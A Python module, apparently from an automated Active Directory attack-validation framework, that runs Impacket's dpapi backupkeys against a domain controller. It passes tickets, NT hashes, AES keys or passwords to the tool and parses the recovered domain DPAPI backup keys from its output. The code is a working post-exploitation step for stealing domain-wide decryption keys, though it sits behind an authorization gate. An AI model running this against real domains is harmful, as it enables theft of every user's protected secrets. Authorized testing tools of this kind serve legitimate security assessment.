"""Retrieve a domain DPAPI backup key through Impacket's LSA read.

This is the Orange Cyberdefense ``dom_admin / Grab backup Keys`` subject. The
tool prints key material; only validated presence reaches the public receipt.
The preferred and legacy key values remain in memory for reveal and composition.
"""
from __future__ import annotations

import re
from pathlib import Path

from .. import proof, states
from ..recommend import ParamSpec, ParamValue, values
from .base import (CAP_DPAPI_KEY, Capability, ExecutorContext, SecretReveal,
                   StepRecord, ValidationExecutor, redact_argv)


_PREFERRED = re.compile(r"(?im)^\s*PRIVATEKEYBLOB:\{([0-9a-f]+)\}\s*$")
_LEGACY = re.compile(r"(?im)^\s*Legacy key:\s*\n\s*0x([0-9a-f]+)\s*$")


def _material(output: str) -> dict[str, str]:
    """Parse complete key blobs, never a banner or a bare success line."""
    found = {}
    for label, pattern, minimum in (("preferred", _PREFERRED, 512),
                                    ("legacy", _LEGACY, 64)):
        match = pattern.search(output or "")
        if match and len(match[1]) % 2 == 0 and len(match[1]) // 2 >= minimum:
            found[label] = match[1].lower()
    return found


class DPAPIBackupKeyExecutor(ValidationExecutor):
    technique = "DPAPI-BACKUP-KEY"
    technique_class = "dpapi"
    terminal_kind = "secret_recovered"
    mutating = False
    verified_recipe = True
    pre = frozenset({states.DC_TGT, states.DA_CREDS})
    eff = frozenset({states.S_DPAPI_BACKUP_KEY})
    recipe_ref = ("impacket-dpapi backupkeys -t <domain/user auth@dc> -dc-ip <dc>; "
                  "validate preferred PRIVATEKEYBLOB; keep key material private")

    def param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        return [ParamSpec(name="dc_host", kind="target_host",
                          description="Domain controller holding the DPAPI backup keys.",
                          recommended=finding.host or ctx.config.dc_ip,
                          rationale="Use the selected domain controller.")]

    def target_identity(self, ctx, finding, params: dict[str, ParamValue]) -> dict:
        host = params["dc_host"].value or finding.host or ctx.config.dc_ip
        return ctx.config.resolve_target_identity(host)

    def steps_preview(self, ctx, finding, params) -> list[str]:
        host = values(params)["dc_host"]
        return [f"impacket-dpapi backupkeys -t <credential>@{host} -dc-ip {ctx.config.dc_ip} "
                "(read-only LSA backup-key retrieval)"]

    @staticmethod
    def _account(principal: str) -> str:
        return (principal or "").rsplit("\\", 1)[-1].split("@", 1)[0]

    def _argv(self, ctx: ExecutorContext, dc_host: str) -> list[str] | None:
        cfg = ctx.config
        caps = ctx.input_caps or {}
        user = self._account(caps.get("principal") or cfg.username or "")
        if not user:
            return None
        base = ["impacket-dpapi", "backupkeys", "-dc-ip", cfg.dc_ip]
        target = f"{cfg.domain}/{user}@{dc_host}"
        if caps.get("ccache"):
            return base + ["-k", "-no-pass", "-t", target]
        if caps.get("nt_hash"):
            value = caps["nt_hash"]
            return base + ["-hashes", value if ":" in value else ":" + value,
                           "-t", target]
        if caps.get("aes_key"):
            return base + ["-aesKey", caps["aes_key"], "-k", "-no-pass", "-t", target]
        if caps.get("password"):
            return base + ["-t", f"{cfg.domain}/{user}:{caps['password']}@{dc_host}"]
        if cfg.nt_hash:
            return base + ["-hashes", cfg.nt_hash if ":" in cfg.nt_hash else ":" + cfg.nt_hash,
                           "-t", target]
        if cfg.aes_key:
            return base + ["-aesKey", cfg.aes_key, "-k", "-no-pass", "-t", target]
        if cfg.password is not None:
            return base + ["-t", f"{cfg.domain}/{user}:{cfg.password}@{dc_host}"]
        return None

    def execute(self, ctx: ExecutorContext, finding, params: dict[str, ParamValue]) -> dict:
        dc_host = values(params)["dc_host"]
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "method": None, "verified": True}}
        artifact = {"steps": [], "gate": gate, "mutation": mutation,
                    "terminal_fact": None, "complete": False, "errors": [],
                    "_backup_keys": {}, "_reveal": []}
        verdict = ctx.authorizer.authorize("dpapi_backup_key_read", {"dc_host": dc_host})
        if verdict == "denied":
            gate.update(classifier="denied", op="dpapi_backup_key_read")
            artifact["errors"].append("gate_denied:dpapi_backup_key_read")
            return artifact
        if verdict == "approved":
            gate.update(classifier="approved", op="dpapi_backup_key_read")

        argv = self._argv(ctx, dc_host)
        if argv is None:
            artifact["errors"].append("missing_auth")
            return artifact
        Path(ctx.output_dir).mkdir(parents=True, exist_ok=True)
        res = ctx.runner.run(argv, env=dict(ctx.env) if ctx.env else None,
                             timeout=ctx.config.tool_timeout_s, cwd=str(ctx.output_dir))
        material = _material((res.stdout or "") + "\n" + (res.stderr or ""))
        complete = (res.returncode == 0 and not res.error and not res.timed_out
                    and "preferred" in material)
        artifact["steps"].append(StepRecord(
            name="dpapi_backup_key_read", ok=complete, argv_display=redact_argv(argv),
            returncode=res.returncode,
            note="preferred key recovered" if complete else "preferred key not confirmed").as_step())
        artifact["_backup_keys"] = material
        artifact["_reveal"] = [SecretReveal(self.technique, "dpapi_backup_key_" + kind,
                                            ctx.config.domain, value)
                               for kind, value in material.items()]
        artifact["terminal_fact"] = proof.build_terminal_fact(
            self.terminal_kind, ok=complete,
            predicate=f"retrieved a domain DPAPI preferred backup key from {dc_host}",
            proof_token=proof.proof_token(self.technique, ctx.config.domain, dc_host,
                                          "preferred_key_recovered"),
            extra={"preferred_present": "preferred" in material,
                   "legacy_present": "legacy" in material})
        artifact["complete"] = complete
        if not complete:
            artifact["errors"].append("preferred_backup_key_not_recovered")
        return artifact

    def revealed_secrets(self, artifact: dict) -> list[SecretReveal]:
        return list(artifact.get("_reveal", []))

    def produced(self, ctx, finding, params, artifact) -> list[Capability]:
        if not artifact.get("complete") or not artifact.get("_backup_keys"):
            return []
        return [Capability(state=states.S_DPAPI_BACKUP_KEY, channel=CAP_DPAPI_KEY,
                           value=dict(artifact["_backup_keys"]),
                           principal=ctx.config.username, domain=ctx.config.domain,
                           source_technique=self.technique)]
